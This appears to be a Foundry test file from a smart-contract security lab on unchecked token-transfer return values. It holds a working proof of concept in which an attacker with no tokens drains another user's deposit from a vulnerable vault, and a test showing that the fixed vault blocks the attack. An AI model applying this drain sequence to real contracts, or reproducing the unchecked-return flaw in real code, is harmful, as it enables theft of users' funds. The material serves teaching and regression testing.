// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Test} from "forge-std/Test.sol";
import {SilentToken} from "./SilentToken.sol";
import {TokenVault, IToken} from "./TokenVault.sol";
import {TokenVaultFixed} from "./TokenVaultFixed.sol";

contract Lab3UncheckedReturnTest is Test {
    SilentToken token;
    TokenVault vault;
    address alice = makeAddr("alice");
    address attacker = makeAddr("attacker");

    function setUp() public {
        token = new SilentToken();
        vault = new TokenVault(IToken(address(token)));

        // Alice co 100 token va gui het vao vault
        token.mint(alice, 100);
        vm.startPrank(alice);
        token.approve(address(vault), 100);
        vault.deposit(100);
        vm.stopPrank();
        // attacker co 0 token
    }

    function test_AttackWorksOnVulnerable() public {
        vm.startPrank(attacker);
        token.approve(address(vault), 100);
        vault.deposit(100);
        assertEq(vault.deposits(attacker), 100);
        assertEq(token.balanceOf(attacker), 0);
        assertEq(token.balanceOf(address(vault)), 100);
        vault.withdraw(100);
        vm.stopPrank();

        assertEq(token.balanceOf(attacker), 100);
        assertEq(token.balanceOf(address(vault)), 0);
        assertEq(vault.deposits(alice), 100);
    }

    function test_AttackFailsOnFixed() public {
        SilentToken fixedTestToken = new SilentToken();
        TokenVaultFixed fixedVault = new TokenVaultFixed(IToken(address(fixedTestToken)));
        fixedTestToken.mint(alice, 100);

        vm.startPrank(alice);
        fixedTestToken.approve(address(fixedVault), 100);
        fixedVault.deposit(100);
        vm.stopPrank();

        vm.startPrank(attacker);
        fixedTestToken.approve(address(fixedVault), 100);
        vm.expectRevert(bytes("Deposit transfer failed"));
        fixedVault.deposit(100);
        vm.expectRevert(bytes("Not enough"));
        fixedVault.withdraw(100);
        vm.stopPrank();

        assertEq(fixedVault.deposits(attacker), 0);
        assertEq(fixedTestToken.balanceOf(attacker), 0);
        assertEq(fixedVault.deposits(alice), 100);
        assertEq(fixedTestToken.balanceOf(address(fixedVault)), 100);
    }
}
